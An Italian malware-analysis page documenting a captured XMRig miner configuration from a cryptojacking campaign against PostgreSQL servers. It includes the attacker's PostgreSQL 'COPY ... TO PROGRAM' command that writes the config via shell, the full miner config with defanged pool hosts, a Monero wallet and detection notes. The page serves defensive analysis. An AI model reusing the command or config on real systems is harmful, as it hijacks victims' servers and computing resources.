# Config XMRig completa (cattura del 2026-12-08 20:42 UTC)

Scritta in `/tmp/.x/config.json` con `COPY (SELECT t FROM _wf) TO PROGRAM 'base64 -d > /tmp/.x/config.json'`.
SHA-256 del file decodificato: `95f5df410163b693ce1109bd47bacdf9d0e88b43e171f98eeb33e6f6cc711136` (1174 byte).

Questa cattura completa il frammento di [03_config_fragment.md](03_config_fragment.md): la parte iniziale è identica, a parte il percorso del log (ora `/tmp/.x/xmr.log`).

```json
{
  "autosave": false,
  "background": true,
  "colors": false,
  "log-file": "/tmp/.x/xmr.log",
  "print-time": 15,
  "dns": { "ipv6": false, "ttl": 30 },
  "cpu": { "enabled": true, "huge-pages": true, "max-threads-hint": 100, "priority": 5 },
  "donate-level": 0,
  "http": { "enabled": true, "host": "127.0.0.1", "port": 18001, "restricted": true },
  "pools": [
    { "url": "xmr-ru.kryptex[.]network:7029", "user": "<WALLET>.PG1028PL", "pass": "x", "coin": "monero", "keepalive": true, "tls": false, "enabled": true },
    { "url": "xmr-us-east1.nanopool[.]org:10300", "user": "<WALLET>.PG1028PL", "pass": "x", "coin": "monero", "keepalive": true, "tls": false, "enabled": true },
    { "url": "xmr-hk.kryptex[.]network:7029", "user": "<WALLET>.PG1028PL", "pass": "x", "coin": "monero", "keepalive": true, "tls": false, "enabled": true }
  ],
  "randomx": { "mode": "fast" },
  "retries": 3,
  "retry-pause": 5
}
```

`<WALLET>` (Monero, 95 caratteri):

```
4Ao7AGamzR4cs4E4uK5tcFF9TR6ouXMY4LAi64jHGYQZRWYCupQ7coBGzE7BtcHBWvQFreNEMg1s9iws7ejgwZtB1gQ55Uq
```

| Chiave | Effetto |
|---|---|
| `donate-level: 0` | Disattiva la donazione agli sviluppatori di XMRig |
| `http` su `127.0.0.1:18001`, `restricted` | API locale in sola lettura (porta insolita: utile per il rilevamento) |
| `pools` | Tre pool pubblici senza TLS: Kryptex (RU, HK) e Nanopool (US-East) |
| `user` `<WALLET>.PG1028PL` | Nome del worker fisso: tutte le vittime PostgreSQL di questa variante appaiono come `PG1028PL` |
| `randomx.mode: fast` | Dataset RandomX completo in RAM (circa 2 GB) |

Nota: lo script [07_watch.sh](07_watch.sh) usa come pool di ripiego `xmr-us-east1.nanopool[.]org:10343` (porta diversa da quella della config) solo nel messaggio di telemetria, quando il log non contiene ancora un job.
